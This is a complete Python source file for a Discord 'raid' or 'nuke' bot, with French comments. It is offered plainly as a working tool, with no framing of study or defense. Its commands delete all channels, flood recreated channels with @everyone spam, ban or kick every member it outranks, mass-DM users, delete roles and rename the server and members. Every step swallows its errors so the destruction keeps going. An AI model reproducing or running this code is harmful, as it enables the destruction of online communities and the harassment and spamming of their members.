# bot_raid.py
# Dépendance: pip install -U discord.py

import asyncio
import random
import string

import discord
from discord.ext import commands

TOKEN = "TON_TOKEN_ICI"
OWNER_ID = 123456789012345678  # Remplace par ton ID Discord
PREFIX = "!"
CHANNEL_NAME = "raid"
SPAM_COUNT = 40
CHANNEL_COUNT = 25
RAID_MESSAGE = "@everyone Serveur raid"

intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.message_content = True

bot = commands.Bot(command_prefix=PREFIX, intents=intents, help_command=None)


def owner_only():
    async def predicate(ctx: commands.Context) -> bool:
        return ctx.author.id == OWNER_ID

    return commands.check(predicate)


def rand_suffix(n: int = 4) -> str:
    alphabet = string.ascii_lowercase + string.digits
    return "".join(random.choices(alphabet, k=n))


async def safe_delete_channel(channel: discord.abc.GuildChannel) -> None:
    try:
        await channel.delete(reason="Raid")
    except Exception:
        pass


async def safe_create_text_channel(guild: discord.Guild, name: str) -> discord.TextChannel | None:
    try:
        return await guild.create_text_channel(name=name, reason="Raid")
    except Exception:
        return None


async def spam_channel(channel: discord.TextChannel, message: str, count: int, delay: float = 0.35) -> None:
    for _ in range(count):
        try:
            await channel.send(message)
        except Exception:
            break
        await asyncio.sleep(delay)


@bot.event
async def on_ready() -> None:
    for guild in bot.guilds:
        try:
            await guild.chunk()
        except Exception:
            pass
    print(f"Connecté: {bot.user} (ID: {bot.user.id})")
    print(f"Serveurs: {len(bot.guilds)}")


@bot.event
async def on_command_error(ctx: commands.Context, error: Exception) -> None:
    if isinstance(error, commands.CheckFailure):
        return
    if isinstance(error, commands.MissingRequiredArgument):
        try:
            await ctx.send(f"Argument manquant: `{error.param.name}`")
        except Exception:
            pass
        return
    if isinstance(error, commands.BadArgument):
        try:
            await ctx.send("Argument invalide.")
        except Exception:
            pass
        return
    print(f"[erreur commande] {error!r}")


@bot.command(name="help")
@owner_only()
async def help_cmd(ctx: commands.Context) -> None:
    text = (
        "**Commandes**\n"
        f"`{PREFIX}ping` — latence\n"
        f"`{PREFIX}nuke` — supprime tous les salons puis recrée des salons\n"
        f"`{PREFIX}spam <message>` — spam dans tous les salons texte\n"
        f"`{PREFIX}raid <message>` — nuke + création + spam\n"
        f"`{PREFIX}banall` — bannit tous les membres possibles\n"
        f"`{PREFIX}kickall` — expulse tous les membres possibles\n"
        f"`{PREFIX}dmall <message>` — DM tous les membres non-bots\n"
        f"`{PREFIX}delroles` — supprime les rôles supprimables\n"
        f"`{PREFIX}servername <nom>` — change le nom du serveur\n"
        f"`{PREFIX}massnick <pseudo>` — change le pseudo des membres"
    )
    await ctx.send(text)


@bot.command(name="ping")
@owner_only()
async def ping(ctx: commands.Context) -> None:
    await ctx.send(f"Pong. `{round(bot.latency * 1000)} ms`")


@bot.command(name="nuke")
@owner_only()
@commands.guild_only()
async def nuke(ctx: commands.Context) -> None:
    guild = ctx.guild
    if guild is None:
        return

    for channel in list(guild.channels):
        await safe_delete_channel(channel)
        await asyncio.sleep(0.2)

    for _ in range(CHANNEL_COUNT):
        await safe_create_text_channel(guild, f"{CHANNEL_NAME}-{rand_suffix()}")
        await asyncio.sleep(0.2)


@bot.command(name="spam")
@owner_only()
@commands.guild_only()
async def spam(ctx: commands.Context, *, message: str = RAID_MESSAGE) -> None:
    guild = ctx.guild
    if guild is None:
        return

    for channel in list(guild.text_channels):
        await spam_channel(channel, message, SPAM_COUNT, delay=0.3)


@bot.command(name="raid")
@owner_only()
@commands.guild_only()
async def raid(ctx: commands.Context, *, message: str = RAID_MESSAGE) -> None:
    guild = ctx.guild
    if guild is None:
        return

    # Suppression des salons existants.
    for channel in list(guild.channels):
        await safe_delete_channel(channel)
        await asyncio.sleep(0.15)

    # Recréation des salons.
    created: list[discord.TextChannel] = []
    for _ in range(CHANNEL_COUNT):
        ch = await safe_create_text_channel(guild, f"{CHANNEL_NAME}-{rand_suffix()}")
        if ch is not None:
            created.append(ch)
        await asyncio.sleep(0.15)

    # Spam parallèle dans les salons créés.
    await asyncio.gather(
        *(spam_channel(ch, message, SPAM_COUNT, delay=0.4) for ch in created),
        return_exceptions=True,
    )


@bot.command(name="banall")
@owner_only()
@commands.guild_only()
async def banall(ctx: commands.Context) -> None:
    guild = ctx.guild
    if guild is None:
        return

    for member in list(guild.members):
        if member == guild.me or member == guild.owner:
            continue
        if guild.me.top_role <= member.top_role:
            continue
        try:
            await member.ban(reason="Raid", delete_message_days=0)
        except Exception:
            pass
        await asyncio.sleep(0.2)


@bot.command(name="kickall")
@owner_only()
@commands.guild_only()
async def kickall(ctx: commands.Context) -> None:
    guild = ctx.guild
    if guild is None:
        return

    for member in list(guild.members):
        if member == guild.me or member == guild.owner:
            continue
        if guild.me.top_role <= member.top_role:
            continue
        try:
            await member.kick(reason="Raid")
        except Exception:
            pass
        await asyncio.sleep(0.2)


@bot.command(name="dmall")
@owner_only()
@commands.guild_only()
async def dmall(ctx: commands.Context, *, message: str) -> None:
    guild = ctx.guild
    if guild is None:
        return

    for member in list(guild.members):
        if member.bot:
            continue
        try:
            await member.send(message)
        except Exception:
            pass
        await asyncio.sleep(1.0)


@bot.command(name="delroles")
@owner_only()
@commands.guild_only()
async def delroles(ctx: commands.Context) -> None:
    guild = ctx.guild
    if guild is None:
        return

    for role in list(guild.roles):
        if role.is_default() or role.managed:
            continue
        if role >= guild.me.top_role:
            continue
        try:
            await role.delete(reason="Raid")
        except Exception:
            pass
        await asyncio.sleep(0.2)


@bot.command(name="servername")
@owner_only()
@commands.guild_only()
async def servername(ctx: commands.Context, *, name: str) -> None:
    guild = ctx.guild
    if guild is None:
        return
    try:
        await guild.edit(name=name)
    except Exception:
        pass


@bot.command(name="massnick")
@owner_only()
@commands.guild_only()
async def massnick(ctx: commands.Context, *, nick: str) -> None:
    guild = ctx.guild
    if guild is None:
        return

    for member in list(guild.members):
        if member == guild.owner:
            continue
        if guild.me.top_role <= member.top_role:
            continue
        try:
            await member.edit(nick=nick, reason="Raid")
        except Exception:
            pass
        await asyncio.sleep(0.3)


if __name__ == "__main__":
    if not TOKEN or TOKEN == "TON_TOKEN_ICI":
        raise SystemExit("Configure TOKEN avant de lancer le bot.")
    bot.run(TOKEN)
